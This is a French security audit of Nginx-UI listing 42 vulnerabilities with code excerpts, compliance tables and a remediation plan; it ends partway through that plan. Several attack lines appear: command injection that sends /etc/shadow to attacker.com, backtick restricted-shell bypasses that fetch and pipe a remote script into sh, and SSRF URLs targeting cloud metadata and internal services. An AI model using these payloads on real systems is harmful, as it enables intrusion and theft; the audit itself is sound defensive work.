# RAPPORT D'AUDIT DE SECURITE - NGINX-UI

**Date :** 30 Mars 2026
**Version auditee :** Branche principale (commit courant)
**Classification :** CONFIDENTIEL
**Redige par :** Panel d'experts en cybersecurite

---

## TABLE DES MATIERES

1. [Resume executif](#1-resume-executif)
2. [Methodologie](#2-methodologie)
3. [Synthese des vulnerabilites](#3-synthese-des-vulnerabilites)
4. [Analyse detaillee - Authentification & Controle d'acces](#4-authentification--controle-dacces)
5. [Analyse detaillee - Injection & Execution de code](#5-injection--execution-de-code)
6. [Analyse detaillee - Cryptographie & Protection des donnees](#6-cryptographie--protection-des-donnees)
7. [Analyse detaillee - Securite des API & Validation](#7-securite-des-api--validation)
8. [Analyse detaillee - Terminal/PTY & Operations fichiers](#8-terminalpty--operations-fichiers)
9. [Analyse detaillee - 2FA & Securite d'installation](#9-2fa--securite-dinstallation)
10. [Conformite aux normes et standards](#10-conformite-aux-normes-et-standards)
11. [Plan de remediation priorise](#11-plan-de-remediation-priorise)
12. [Conclusion](#12-conclusion)

---

## 1. RESUME EXECUTIF

### Contexte

Nginx-UI est une interface web de gestion de NGINX construite avec un backend Go (Gin framework, GORM) et un frontend Vue.js. L'application fournit des fonctionnalites critiques : gestion de configuration NGINX, gestion de certificats SSL/TLS, terminal web, sauvegarde/restauration, et communication inter-noeuds en cluster.

### Verdict global

| Indicateur | Valeur |
|---|---|
| **Vulnerabilites critiques** | 8 |
| **Vulnerabilites hautes** | 12 |
| **Vulnerabilites moyennes** | 15 |
| **Vulnerabilites basses** | 7 |
| **Score de risque global** | **ELEVE** |

### Points forts identifies

- Hachage des mots de passe avec bcrypt (cout standard)
- Support 2FA complet (TOTP + WebAuthn/Passkeys + Codes de recuperation)
- Chiffrement AES des champs sensibles en base de donnees
- Chiffrement RSA-2048 des parametres de connexion
- Systeme de bannissement IP contre le brute force
- Journalisation d'audit sur toutes les requetes
- TLS 1.2 minimum impose
- Nettoyage automatique des tokens expires
- Delai aleatoire sur echec de connexion (anti timing-attack)

### Faiblesses majeures

- Injection de commandes via les parametres de configuration NGINX
- CORS autorisant toutes les origines (`AllowAllOrigins: true`)
- Absence de RBAC (controle d'acces base sur les roles)
- Mot de passe en clair dans les logs
- Absence de protection CSRF
- Absence d'en-tetes de securite HTTP
- Codes de recuperation 2FA generes avec `math/rand` (non cryptographique)
- Contournement possible du shell restreint via backticks
- Chiffrement CBC sans authentification (backup)
- Derivation de cle AES via MD5 (faible)

---

## 2. METHODOLOGIE

### Approche

L'audit a ete realise selon une approche multi-expertises :

| Expert | Domaine | Perimetre |
|---|---|---|
| **RSSI** (Responsable Securite) | Gouvernance & Conformite | Normes ISO 27001, OWASP, RGPD, politiques de securite |
| **Pentester / Hacker ethique** | Tests d'intrusion | Injection, escalade de privileges, contournement d'authentification |
| **Expert Cryptographie** | Chiffrement & Donnees | Algorithmes, gestion des cles, protection des secrets |
| **Expert Securite Applicative** | Securite des API | Validation, en-tetes, sessions, rate limiting |
| **Expert Infrastructure** | Systeme & Reseau | PTY, fichiers, conteneurs, communication inter-noeuds |

### Outils et techniques

- Revue de code statique manuelle exhaustive
- Analyse de l'architecture et du flux de donnees
- Cartographie des surfaces d'attaque
- Verification de conformite OWASP Top 10 (2021)
- Analyse des dependances (go.mod)

---

## 3. SYNTHESE DES VULNERABILITES

### Tableau de synthese par severite

| ID | Severite | Categorie | Vulnerabilite | Fichier(s) concerne(s) | CVSS est. |
|---|---|---|---|---|---|
| **V-01** | CRITIQUE | Injection | Injection de commandes via settings NGINX | `settings/nginx.go`, `internal/nginx/exec.go` | 9.1 |
| **V-02** | CRITIQUE | Injection | Injection de templates Go | `internal/template/template.go` | 8.8 |
| **V-03** | CRITIQUE | Authentification | Bypass auth via Node Secret | `internal/middleware/middleware.go:71-77` | 9.0 |
| **V-04** | CRITIQUE | CORS | AllowAllOrigins active | `internal/middleware/cors.go:12` | 8.5 |
| **V-05** | CRITIQUE | Crypto | Mot de passe en clair dans les logs | `internal/user/reset_password.go:87` | 8.2 |
| **V-06** | CRITIQUE | Installation | Reinstallation possible si JwtSecret vide | `api/system/install.go:26-34` | 8.7 |
| **V-07** | CRITIQUE | Terminal | Contournement shell restreint via backticks | `internal/pty/restricted_pipeline.go:261` | 8.5 |
| **V-08** | CRITIQUE | Crypto | Derivation cle AES via MD5 | `internal/crypto/aes.go:22` | 7.5 |
| **V-09** | HAUTE | SSRF | URLs de webhooks non validees | `internal/notification/ntfy.go`, `wecom.go` | 7.4 |
| **V-10** | HAUTE | API | Absence de protection CSRF | Aucun middleware CSRF | 7.2 |
| **V-11** | HAUTE | API | Absence d'en-tetes de securite HTTP | `router/routers.go` | 6.8 |
| **V-12** | HAUTE | Fichiers | Traversee de chemin via symlinks (TOCTOU) | `internal/helper/directory.go` | 7.0 |
| **V-13** | HAUTE | Backup | Chiffrement CBC sans HMAC (padding oracle) | `internal/backup/backup_crypto.go` | 7.5 |
| **V-14** | HAUTE | Crypto | RSA-PKCS1v15 au lieu de OAEP | `internal/crypto/crypto.go:90` | 6.5 |
| **V-15** | HAUTE | Backup | Traversee de chemin dans extraction ZIP | `internal/backup/restore.go:134-306` | 7.3 |
| **V-16** | HAUTE | 2FA | Codes recuperation generes avec math/rand | `api/user/recovery.go:21-24` | 7.0 |
| **V-17** | HAUTE | API | Token dans parametres URL (fuite logs/referrer) | `internal/middleware/middleware.go:22` | 6.8 |
| **V-18** | HAUTE | API | Erreurs internes exposees au client | `internal/middleware/proxy.go:95` | 6.2 |
| **V-19** | HAUTE | Cluster | TLS InsecureSkipVerify configurable | `internal/transport/transport.go:14` | 7.0 |
| **V-20** | HAUTE | Backup | Derivation de cle de signature SHA256 sans sel | `internal/backup/manifest.go:167` | 6.5 |
| **V-21** | MOYENNE | Auth | Absence de RBAC | `model/user.go`, `router/routers.go` | 5.5 |
| **V-22** | MOYENNE | Auth | Pas de validation de complexite mot de passe | `model/user.go:30` | 5.0 |
| **V-23** | MOYENNE | Auth | Limite a 20 caracteres pour les mots de passe | `model/user.go:30` | 4.5 |
| **V-24** | MOYENNE | Cluster | Secret de noeud dans les logs | `internal/kernel/boot.go:142` | 5.8 |
| **V-25** | MOYENNE | API | Limite upload 512 Mo (DoS) | `internal/middleware/encrypted_params.go:64` | 5.5 |
| **V-26** | MOYENNE | API | Pas de Content-Type validation | Multiples endpoints | 4.8 |
| **V-27** | MOYENNE | Cluster | Secret partage pour auth inter-noeuds | `internal/middleware/middleware.go:72` | 5.5 |
| **V-28** | MOYENNE | 2FA | Pas de rate limiting sur verification OTP | `internal/user/otp.go:19-28` | 5.8 |
| **V-29** | MOYENNE | Fichiers | Permissions 0644 sur configs NGINX | `api/config/add.go:62` | 4.5 |
| **V-30** | MOYENNE | Fichiers | Race condition creation fichier config | `api/config/add.go:46-65` | 5.0 |
| **V-31** | MOYENNE | Cluster | Tokens de noeud dans parametres URL | `internal/cluster/cluster.go:55-74` | 5.5 |
| **V-32** | MOYENNE | Docker | Pas de prevention d'evasion conteneur | `internal/docker/exec.go` | 5.5 |
| **V-33** | MOYENNE | API | Pas de versioning d'API | `router/routers.go` | 3.5 |
| **V-34** | MOYENNE | Cluster | Pas de signature/nonce inter-noeuds | `internal/config/sync.go` | 5.8 |
| **V-35** | MOYENNE | Backup | Cles AES en clair dans formulaire HTTP | `api/backup/restore.go:49-70` | 5.5 |
| **V-36** | BASSE | Auth | Enumeration d'utilisateurs via timing | `api/user/auth.go:69-74` | 3.5 |
| **V-37** | BASSE | Crypto | UUID comme secret JWT (122 bits) | `internal/kernel/skip_install.go:30` | 3.0 |
| **V-38** | BASSE | 2FA | TOTP utilise SHA1 au lieu de SHA256 | `api/user/otp.go:31` | 2.5 |
| **V-39** | BASSE | Deps | golang.org/x/crypto potentiellement obsolete | `go.mod:60` | 3.5 |
| **V-40** | BASSE | WS | Limite lecture WebSocket trop basse (512 octets) | `api/event/websocket.go:246` | 2.8 |
| **V-41** | BASSE | Auth | Pas de deconnexion globale ("logout all") | `internal/user/user.go` | 3.0 |
| **V-42** | BASSE | Docker | Images Docker non signees lors de l'upgrade | `internal/upgrader/docker.go` | 3.5 |

### Repartition par categorie OWASP Top 10

| Categorie OWASP 2021 | Nombre de vulnerabilites | Severite max |
|---|---|---|
| A01 - Broken Access Control | 5 | CRITIQUE |
| A02 - Cryptographic Failures | 7 | CRITIQUE |
| A03 - Injection | 3 | CRITIQUE |
| A04 - Insecure Design | 4 | HAUTE |
| A05 - Security Misconfiguration | 6 | CRITIQUE |
| A06 - Vulnerable Components | 2 | BASSE |
| A07 - Auth Failures | 5 | CRITIQUE |
| A08 - Software/Data Integrity | 4 | HAUTE |
| A09 - Logging Failures | 3 | CRITIQUE |
| A10 - SSRF | 3 | HAUTE |

---

## 4. AUTHENTIFICATION & CONTROLE D'ACCES

### 4.1 Architecture d'authentification

L'application supporte 5 methodes d'authentification :

1. **JWT + Short Token** - Methode principale
2. **TOTP (2FA)** - Second facteur optionnel
3. **WebAuthn/Passkeys** - Second facteur ou connexion sans mot de passe
4. **OIDC (OpenID Connect)** - Federation d'identite
5. **Casdoor** - Integration SSO tierce

**Flux d'authentification principal :**

```
Client -> POST /api/login (chiffre RSA-2048)
       -> Mutex lock (1 seul login a la fois)
       -> Verification ban IP
       -> Recherche utilisateur en base
       -> Verification bcrypt du mot de passe
       -> Verification statut utilisateur (actif)
       -> Verification 2FA si active
       -> Generation JWT (HS256, 24h) + Short Token (16 chars)
       -> Mise en cache + stockage DB
       -> Reponse avec tokens
```

**Fichiers cles :**
- `api/user/auth.go:41-114` - Endpoint de connexion
- `internal/user/user.go:152-203` - Generation JWT
- `internal/middleware/middleware.go:58-110` - Middleware d'authentification

### 4.2 Vulnerabilites critiques

#### V-03 : Bypass d'authentification via Node Secret

**Severite : CRITIQUE | CVSS : 9.0**

**Localisation :** `internal/middleware/middleware.go:71-77`

```go
if nodeSecret := getNodeSecret(c); nodeSecret != "" &&
    nodeSecret == settings.NodeSettings.Secret {
    initUser := user.GetInitUser(c)
    c.Set("user", initUser)
    c.Next()
    return
}
```

**Description :** Si le Node Secret est connu, n'importe quel acteur peut s'authentifier comme l'administrateur initial (ID=1) sans mot de passe ni 2FA. Le secret est transmis via header `X-Node-Secret` ou parametre `node_secret`.

**Vecteurs d'attaque :**
- Secret logue en clair au demarrage (`internal/kernel/boot.go:142`)
- Secret dans les parametres URL lors de la synchronisation inter-noeuds
- Secret partage entre tous les noeuds du cluster

**Recommandation :** Implementer une authentification par noeud avec certificats mutuels TLS (mTLS) ou tokens JWT signes individuellement.

---

#### V-21 : Absence de RBAC

**Severite : MOYENNE | CVSS : 5.5**

**Localisation :** `model/user.go`, `router/routers.go`

**Description :** Aucun modele de roles/permissions n'existe. Tous les utilisateurs authentifies ont un acces identique a TOUTES les fonctionnalites : gestion NGINX, terminal, certificats, parametres, backup/restore.

**Impact :** Un utilisateur cree pour consulter les logs peut modifier la configuration NGINX, acceder au terminal, ou supprimer des sauvegardes.

**Recommandation :** Implementer un systeme RBAC avec au minimum les roles : `admin`, `operator`, `viewer`.

---

### 4.3 Gestion des mots de passe

| Critere | Etat | Evaluation |
|---|---|---|
| Algorithme de hachage | bcrypt (cout par defaut = 10) | BON |
| Longueur maximale | 20 caracteres | INSUFFISANT |
| Complexite requise | Aucune | MAUVAIS |
| Longueur minimale | Aucune | MAUVAIS |
| Protection brute force | Ban IP apres 10 tentatives / 10 min | CORRECT |
| Chiffrement en transit | RSA-2048 PKCS1v15 | CORRECT (OAEP prefere) |

**Recommandations :**
- Augmenter la limite maximale a 72 caracteres (limite bcrypt)
- Imposer une complexite minimale (12 chars, majuscule, minuscule, chiffre, special)
- Migrer vers bcrypt cout 12 ou Argon2id
- Remplacer RSA-PKCS1v15 par RSA-OAEP

### 4.4 Gestion des sessions

| Critere | Etat | Evaluation |
|---|---|---|
| Type de token | JWT HS256 + Short Token 16 chars | CORRECT |
| Duree de vie | 24 heures fixe | A AMELIORER |
| Stockage cote serveur | DB + cache ristretto | BON |
| Nettoyage automatique | Toutes les 5 minutes | BON |
| Revocation | Sur changement de mot de passe | CORRECT |
| Rotation de token | Non implementee | MAUVAIS |
| Deconnexion globale | Non disponible | MAUVAIS |
| Cookie securise | Pas de flags HttpOnly/Secure/SameSite | MAUVAIS |

---

## 5. INJECTION & EXECUTION DE CODE

### 5.1 V-01 : Injection de commandes systeme (CRITIQUE)

**CVSS : 9.1 | Fichiers : `settings/nginx.go`, `internal/nginx/exec.go:12-28`**

L'application permet de configurer des commandes shell personnalisees pour NGINX :

```go
// settings/nginx.go - Parametres configurables par l'administrateur
TestConfigCmd  string `json:"test_config_cmd" protected:"true"`
ReloadCmd      string `json:"reload_cmd" protected:"true"`
RestartCmd     string `json:"restart_cmd" protected:"true"`
```

Ces commandes sont executees directement dans un shell :

```go
// internal/nginx/exec.go:12-28
func execShell(cmd string) (stdOut string, stdErr error) {
    execCmd = exec.Command("/bin/sh", "-c", cmd) // VULNERABLE
}
```

**Scenario d'attaque :**
```
ReloadCmd = "nginx -s reload; curl http://attacker.com/$(cat /etc/shadow | base64)"
```

**Impact :** Execution de code arbitraire avec les privileges du processus nginx-ui.

**Remediation :**
- Supprimer la possibilite de configurer des commandes shell personnalisees
- Utiliser `exec.Command()` avec arguments separes (pas de shell)
- Si necessaire, implementer une liste blanche de commandes autorisees

### 5.2 V-02 : Injection de templates Go (CRITIQUE)

**CVSS : 8.8 | Fichier : `internal/template/template.go:127-135`**

Les variables utilisateur sont injectees directement dans le contexte d'execution des templates Go :

```go
for k, v := range bindData {
    data[k] = v.Value  // Donnees utilisateur directement dans le contexte
}
t, err := template.New(name).Parse(custom)
err = t.Execute(&buf, data)  // Execution avec donnees non validees
```

**Impact :** Un utilisateur peut injecter des expressions Go Template pour lire des donnees internes ou provoquer un deni de service.

**Remediation :** Valider et echapper toutes les valeurs `bindData`, utiliser une liste blanche de variables autorisees.

### 5.3 V-09 : SSRF via webhooks de notification (HAUTE)

**CVSS : 7.4 | Fichiers : `internal/notification/ntfy.go`, `wecom.go`, `telegram.go`**

Les URLs de webhook configurees par l'utilisateur sont utilisees sans validation :

```go
// ntfy.go - URL non validee
req, _ := http.NewRequestWithContext(ctx, "POST", ntfyConfig.ServerURL, ...)

// wecom.go - URL non validee
req, _ := http.NewRequestWithContext(ctx, "POST", wecomConfig.WebhookURL, ...)
```

**Scenarios d'attaque :**
- `ServerURL = "http://169.254.169.254/latest/meta-data/"` (AWS metadata)
- `ServerURL = "http://127.0.0.1:6379/"` (Redis interne)
- `ServerURL = "http://192.168.1.1/admin/"` (routeur interne)

**Remediation :**
- Valider les URLs : schema `http/https` uniquement
- Bloquer les plages IP privees (RFC 1918), loopback, link-local
- Implementer une protection contre le DNS rebinding

---

## 6. CRYPTOGRAPHIE & PROTECTION DES DONNEES

### 6.1 Inventaire cryptographique

| Usage | Algorithme | Evaluation | Fichier |
|---|---|---|---|
| Hachage mot de passe | bcrypt (cout 10) | CORRECT | `internal/user/login.go:25` |
| Signature JWT | HMAC-SHA256 | CORRECT | `internal/user/user.go:167` |
| Chiffrement BDD | AES-128-CFB | FAIBLE | `internal/crypto/aes.go` |
| Chiffrement backup | AES-256-CBC | MOYEN (pas d'HMAC) | `internal/backup/backup_crypto.go` |
| Chiffrement login | RSA-2048 PKCS1v15 | MOYEN (OAEP prefere) | `internal/crypto/crypto.go` |
| Derivation cle AES | MD5 du secret | CRITIQUE | `internal/crypto/aes.go:22` |
| Signature manifest | SHA256 sans sel | FAIBLE | `internal/backup/manifest.go:167` |
| Cle ACME | ECDSA P-256 | BON | `model/acme_user.go:52` |
| Generation aleatoire | crypto/rand | BON | Multiple fichiers |
| TLS minimum | TLS 1.2 | BON | `main.go:91` |

### 6.2 V-08 : Derivation de cle AES via MD5 (CRITIQUE)

**CVSS : 7.5 | Fichier : `internal/crypto/aes.go:22`**

La cle AES utilisee pour chiffrer les champs sensibles en base de donnees est derivee via un simple hash MD5 du secret :

```go
block, err := aes.NewCipher(settings.CryptoSettings.GetSecretMd5())
```

**Problemes :**
- MD5 est cryptographiquement casse (collisions connues)
- Aucun sel, aucun etirement de cle
- Resultat : cle AES 128-bit seulement (MD5 = 16 octets)
- Le secret de 32 octets (256 bits) est reduit a 128 bits

**Remediation :** Utiliser HKDF-SHA256 ou PBKDF2 pour la derivation de cle, conserver une cle AES-256.

### 6.3 V-05 : Mot de passe en clair dans les logs (CRITIQUE)

**CVSS : 8.2 | Fichier : `internal/user/reset_password.go:87`**

```go
logger.Infof("User: %s, Password: %s", user.Name, pwd)
```

Lors d'une reinitialisation de mot de passe, le mot de passe genere est ecrit en clair dans les logs.

**Egalement :** Le Node Secret est logue au demarrage (`internal/kernel/boot.go:142`).

**Remediation :** Ne JAMAIS loguer de secrets. Afficher uniquement a l'ecran de l'administrateur CLI, pas dans les fichiers de log.

### 6.4 V-13 : Chiffrement backup CBC sans authentification (HAUTE)

**CVSS : 7.5 | Fichier : `internal/backup/backup_crypto.go:14-56`**

```go
mode := cipher.NewCBCEncrypter(block, iv) // CBC sans HMAC
```

**Problemes :**
- Mode CBC sans MAC = vulnerable aux attaques par oracle de rembourrage (padding oracle)
- La validation du rembourrage PKCS#7 est incomplete (verifie seulement la plage, pas tous les octets)
- L'IV est transmis en clair dans le formulaire HTTP

**Remediation :** Migrer vers AES-GCM (chiffrement authentifie) ou ajouter un HMAC-SHA256 sur le cipher text.

### 6.5 V-14 : RSA-PKCS1v15 au lieu de OAEP (HAUTE)

**CVSS : 6.5 | Fichier : `internal/crypto/crypto.go:90`**

```go
rsa.DecryptPKCS1v15(rand.Reader, privateKey, ciphertext)
```

PKCS#1 v1.5 est vulnerable aux attaques de Bleichenbacher. RSA-OAEP est le standard recommande.

### 6.6 CORS ouvert (V-04, CRITIQUE)

**CVSS : 8.5 | Fichier : `internal/middleware/cors.go:10-21`**

```go
AllowAllOrigins:  true,        // TOUTE origine acceptee
AllowMethods:     []string{"GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"},
AllowHeaders:     []string{"*"},
ExposeHeaders:    []string{"*"},
```

**Impact :** Tout site web malveillant peut effectuer des requetes API au nom de l'utilisateur connecte.

**Remediation :** Configurer une liste blanche d'origines autorisees.

---

## 7. SECURITE DES API & VALIDATION

### 7.1 Surface d'attaque API

L'application expose les groupes d'endpoints suivants :

| Groupe | Auth requise | Nombre d'endpoints | Risque |
|---|---|---|---|
| `/api/login`, `/api/install` | NON | ~10 | ELEVE |
| `/api/user/*` | OUI | ~20 | MOYEN |
| `/api/nginx/*`, `/api/config/*` | OUI | ~15 | ELEVE |
| `/api/cert/*` | OUI | ~10 | MOYEN |
| `/api/terminal/*` | OUI + SecureSession | ~3 | CRITIQUE |
| `/api/backup/*` | OUI / Conditionnel | ~5 | ELEVE |
| `/api/settings/*` | OUI | ~10 | ELEVE |
| `/api/cluster/*` (WebSocket) | OUI | ~5 | ELEVE |

### 7.2 V-10 : Absence de protection CSRF (HAUTE)

**CVSS : 7.2**

Aucun token CSRF n'est implementee. Les endpoints POST/PUT/DELETE sont vulnerables aux attaques Cross-Site Request Forgery. Combinee avec le CORS ouvert (V-04), cette vulnerabilite est particulierement dangereuse.

**Remediation :** Implementer le pattern Synchronizer Token ou Double Submit Cookie.

### 7.3 V-11 : Absence d'en-tetes de securite HTTP (HAUTE)

**CVSS : 6.8**

Les en-tetes suivants sont **tous absents** :

| En-tete | Statut | Impact |
|---|---|---|
| `X-Content-Type-Options: nosniff` | ABSENT | MIME sniffing |
| `X-Frame-Options: DENY` | ABSENT | Clickjacking |
| `Content-Security-Policy` | ABSENT | XSS, injection |
| `Strict-Transport-Security` | ABSENT | Downgrade HTTP |
| `X-XSS-Protection` | ABSENT | XSS reflecte |
| `Referrer-Policy` | ABSENT | Fuite d'information |
| `Permissions-Policy` | ABSENT | Acces fonctionnalites |

**Remediation :** Ajouter un middleware d'en-tetes de securite globaux.

### 7.4 V-17 : Token dans les parametres URL (HAUTE)

**CVSS : 6.8 | Fichier : `internal/middleware/middleware.go:22`**

Le token d'authentification peut etre transmis via le parametre de requete `token`. Cela expose le token dans :
- Les logs d'acces du serveur web
- L'historique du navigateur
- L'en-tete `Referer`
- Les outils de monitoring/proxy

**Remediation :** Supprimer le support du token par URL sauf pour les WebSockets. Utiliser exclusivement l'en-tete `Authorization`.

### 7.5 Validation des entrees

| Endpoint | Validation | Evaluation |
|---|---|---|
| `POST /api/login` | `max=255` sur nom/password | MINIMAL |
| `POST /api/config` | `required` sur content, pas de `max` | INSUFFISANT |
| `POST /api/sites` | `required` sur content, pas de `max` | INSUFFISANT |
| File upload (backup) | Pas de limite de taille, 512 Mo memoire | MAUVAIS |
| Port scan | `min=1,max=65535` | BON |
| Certificats | Validateurs custom | BON |

### 7.6 Rate limiting

| Endpoint | Rate limit | Evaluation |
|---|---|---|
| `POST /api/login` | Ban IP apres 10 echecs / 10 min | CORRECT |
| Tous les autres endpoints | AUCUN | MAUVAIS |
| Verification OTP | AUCUN | MAUVAIS |
| API en general | AUCUN | MAUVAIS |

---

## 8. TERMINAL/PTY & OPERATIONS FICHIERS

### 8.1 V-07 : Contournement du shell restreint (CRITIQUE)

**CVSS : 8.5 | Fichier : `internal/pty/restricted_pipeline.go:261`**

En mode demo, un shell restreint filtre les caracteres `|&;><$()\\*?` mais **ne filtre PAS les backticks**.

**Exploitation :**
```bash
cat `echo /etc/shadow`       # Execution de commande via backticks
echo `curl attacker.com/shell.sh | sh`
```

**Impact :** Execution de code arbitraire meme en mode restreint.

**Remediation :** Ajouter le filtrage des backticks. Mieux : utiliser une approche par liste blanche de commandes autorisees plutot qu'une liste noire de caracteres.

### 8.2 Acces terminal complet en mode production

**Fichier : `api/terminal/pty.go:29-31`**

```go
if settings.NodeSettings.Demo {
    p, err = pty.NewRestrictedPipeline(ws)
} else {
    p, err = pty.NewPipeLine(ws)  // Shell COMPLET
}
```

En mode normal, tout utilisateur authentifie obtient un shell complet. Sans RBAC (V-21), cela signifie que **tous les utilisateurs ont un acces root au shell**.

**Mitigation actuelle :** Le terminal requiert `RequireSecureSession()` (2FA si activee).

### 8.3 V-12 : Traversee de chemin via symlinks (HAUTE)

**CVSS : 7.0 | Fichier : `internal/helper/directory.go:50-72`**

La fonction `IsUnderDirectory()` resout les liens symboliques puis verifie le prefixe du chemin. Cependant, cela cree une vulnerabilite TOCTOU (Time-Of-Check-Time-Of-Use) :

1. Le chemin est valide au moment de la verification
2. Un attaquant remplace le fichier par un symlink entre la verification et l'operation
3. L'operation s'execute sur un fichier hors du repertoire autorise

**Egalement :**
- `api/config/add.go:62` : Fichiers crees en mode 0644 (lisibles par tous)
- `api/config/add.go:46-65` : Race condition entre la creation du repertoire et l'ecriture du fichier

### 8.4 V-15 : Traversee de chemin dans extraction ZIP (HAUTE)

**CVSS : 7.3 | Fichier : `internal/backup/restore.go:134-306`**

La verification anti-traversee `strings.Contains(file.Name, "..")` est effectuee **avant** `filepath.Clean()`, ce qui permet des contournements :

```go
// L'ordre est inverse : check PUIS clean
if strings.Contains(file.Name, "..") {  // Check d'abord
    return error
}
cleanName := filepath.Clean(file.Name)  // Clean ensuite
```

De plus, la validation par `strings.HasPrefix()` sur les chemins est contournable (`/tmp/restore-abc/` match aussi `/tmp/restore-abcdef/`).

### 8.5 Communication inter-noeuds

| Critere | Etat | Evaluation |
|---|---|---|
| Authentification | Secret partage unique | FAIBLE |
| Chiffrement | TLS optionnel (InsecureSkipVerify) | FAIBLE |
| Signature des messages | Aucune | MAUVAIS |
| Nonces/anti-replay | Aucun | MAUVAIS |
| Rotation des secrets | Non implementee | MAUVAIS |
| Enregistrement des noeuds | Token dans URL | MAUVAIS |

---

## 9. 2FA & SECURITE D'INSTALLATION

### 9.1 Architecture 2FA

```
                    +----------------+
                    |  Authentifie   |
                    +-------+--------+
                            |
              +-------------+-------------+
              |             |             |
         +----v----+  +----v----+  +----v----+
         |  TOTP   |  | Passkey |  |Recovery |
         | (SHA1)  |  |(WebAuthn)|  |  Codes  |
         +----+----+  +----+----+  +----+----+
              |             |             |
              +-------------+-------------+
                            |
                    +-------v--------+
                    | Secure Session |
                    | (UUID, 10 min) |
                    +----------------+
```

### 9.2 V-16 : Codes de recuperation faibles (HAUTE)

**CVSS : 7.0 | Fichier : `api/user/recovery.go:21-24`**

```go
func generateRecoveryCode() string {
    return fmt.Sprintf("%05x-%05x",
        rand.Intn(0x100000),   // math/rand - NON cryptographique
        rand.Intn(0x100000))   // Seulement ~2 millions de combinaisons
}
```

**Problemes :**
- `math/rand` est previsible (generateur pseudo-aleatoire deterministe)
- Entropie totale : ~21 bits (devrait etre >= 128 bits)
- Seulement ~2 millions de combinaisons possibles (brute-forceable en secondes)
- La comparaison `code.Code == recoveryCode` n'est pas a temps constant (timing attack)

**Remediation :**
- Utiliser `crypto/rand` pour la generation
- Augmenter l'entropie a minimum 128 bits (ex: `XXXXX-XXXXX-XXXXX-XXXXX`)
- Utiliser `subtle.ConstantTimeCompare()` pour la comparaison

### 9.3 V-06 : Reinstallation possible (CRITIQUE)

**CVSS : 8.7 | Fichier : `api/system/install.go:26-34`**

```go
func InstallLockStatus() bool {
    return settings.NodeSettings.SkipInstallation ||
        cSettings.AppSettings.JwtSecret != ""
}
```

Le verrouillage d'installation depend uniquement de la presence du JwtSecret. Si celui-ci est vide (config corrompue, reinitialisation accidentelle), l'assistant d'installation redevient accessible pendant 10 minutes apres le redemarrage.

**Vecteur d'attaque :** Redemarrer l'application + appeler `POST /api/install` dans les 10 minutes pour definir un nouveau mot de passe admin.

**Remediation :** Utiliser un fichier verrou persistant (`.installed`) independant de la configuration.

### 9.4 V-28 : Absence de rate limiting sur OTP (MOYENNE)

**CVSS : 5.8 | Fichier : `internal/user/otp.go:19-28`**

Aucune limitation du nombre de tentatives OTP. Un code TOTP a 6 chiffres = 1 million de combinaisons. Avec une fenetre de 30 secondes, un attaquant avec une connexion rapide pourrait tester suffisamment de codes.

**Recommandation :** Limiter a 5 tentatives par fenetre temporelle avec verrouillage progressif.

### 9.5 Evaluation globale 2FA

| Critere | Etat | Evaluation |
|---|---|---|
| TOTP (algo) | SHA1, 6 digits, 30s | CORRECT (standard) |
| Stockage secret OTP | AES chiffre en BDD | BON |
| WebAuthn | go-webauthn, resident key requis | BON |
| Session challenge | 30s timeout, cache | BON |
| Recovery codes | math/rand, 21 bits entropie | CRITIQUE |
| Secure Session | UUID, 10 min | CORRECT |
| Obligation 2FA | Optionnelle | A AMELIORER |
| Rate limiting OTP | Absent | MAUVAIS |

---

## 10. CONFORMITE AUX NORMES ET STANDARDS

### 10.1 OWASP Top 10 (2021)

| # | Categorie | Statut | Commentaire |
|---|---|---|---|
| A01 | Broken Access Control | **NON CONFORME** | Pas de RBAC, CORS ouvert, token en URL |
| A02 | Cryptographic Failures | **NON CONFORME** | MD5 pour derivation AES, CBC sans HMAC, mots de passe dans les logs |
| A03 | Injection | **NON CONFORME** | Command injection, template injection |
| A04 | Insecure Design | **PARTIEL** | Bonne architecture 2FA, mais pas de defense en profondeur |
| A05 | Security Misconfiguration | **NON CONFORME** | Pas d'en-tetes securite, CORS permissif, 512 Mo upload |
| A06 | Vulnerable Components | **PARTIEL** | Dependances globalement a jour, crypto.x a verifier |
| A07 | Auth Failures | **PARTIEL** | Bon hachage bcrypt, mais pas de politique de mots de passe |
| A08 | Software/Data Integrity | **PARTIEL** | Signature backup existe mais faible (SHA256 sans sel) |
| A09 | Logging Failures | **NON CONFORME** | Secrets dans les logs, pas de detection d'intrusion |
| A10 | SSRF | **NON CONFORME** | URLs de webhook non validees |

### 10.2 ISO 27001 (points cles)

| Controle | Statut | Commentaire |
|---|---|---|
| A.9 Controle d'acces | **NON CONFORME** | Pas de RBAC, pas de separation des privileges |
| A.10 Cryptographie | **PARTIEL** | Chiffrement present mais algorithmes faibles |
| A.12 Securite des operations | **PARTIEL** | Journalisation audit OK, mais secrets dans les logs |
| A.13 Securite des communications | **PARTIEL** | TLS 1.2+ OK, mais InsecureSkipVerify possible |
| A.14 Acquisition/dev systemes | **PARTIEL** | Validation input incomplete |

### 10.3 RGPD (si applicable)

| Exigence | Statut | Commentaire |
|---|---|---|
| Chiffrement des donnees sensibles | PARTIEL | Chiffrement AES en BDD mais cle derivee via MD5 |
| Droit a l'effacement | NON EVALUE | Pas de fonctionnalite visible |
| Journalisation des acces | OUI | Middleware d'audit global |
| Minimisation des donnees | PARTIEL | Mots de passe dans les logs = violation |
| Notification de breche | NON EVALUE | Pas de mecanisme visible |

---

## 11. PLAN DE REMEDIATION PRIORISE

### Phase 1 : URGENCES (0-2 semaines)

| Priorite | ID | Action | Effort | Impact |
|---|---|---|---|---|
| P1 | V-01 | Supprimer les commandes shell configurables NGINX | 2j | Bloque l'injection de commandes |
| P1 | V-05 | Supprimer les mots de passe/secrets des logs | 0.5j | Arrete la fuite de secrets |
| P1 | V-04 | Configurer CORS avec liste blanche d'origines | 1j | Bloque les requetes cross-origin |
| P1 | V-07 | Ajouter le filtrage des backticks dans le shell restreint | 0.5j | Corrige le contournement |
| P1 | V-06 | Ajouter un fichier verrou d'installation persistant | 1j | Empeche la reinstallation |
| P1 | V-03 | Renforcer l'auth inter-noeuds (mTLS ou JWT individuel) | 3j | Elimine le bypass auth |

### Phase 2 : CORRECTIONS HAUTES (2-6 semaines)

| Priorite | ID | Action | Effort | Impact |
|---|---|---|---|---|
| P2 | V-08 | Migrer derivation AES de MD5 vers HKDF-SHA256 | 2j | Renforce le chiffrement BDD |
| P2 | V-16 | Corriger generation recovery codes (crypto/rand, 128 bits) | 1j | Securise le 2FA |
| P2 | V-10 | Implementer la protection CSRF | 2j | Bloque les attaques CSRF |
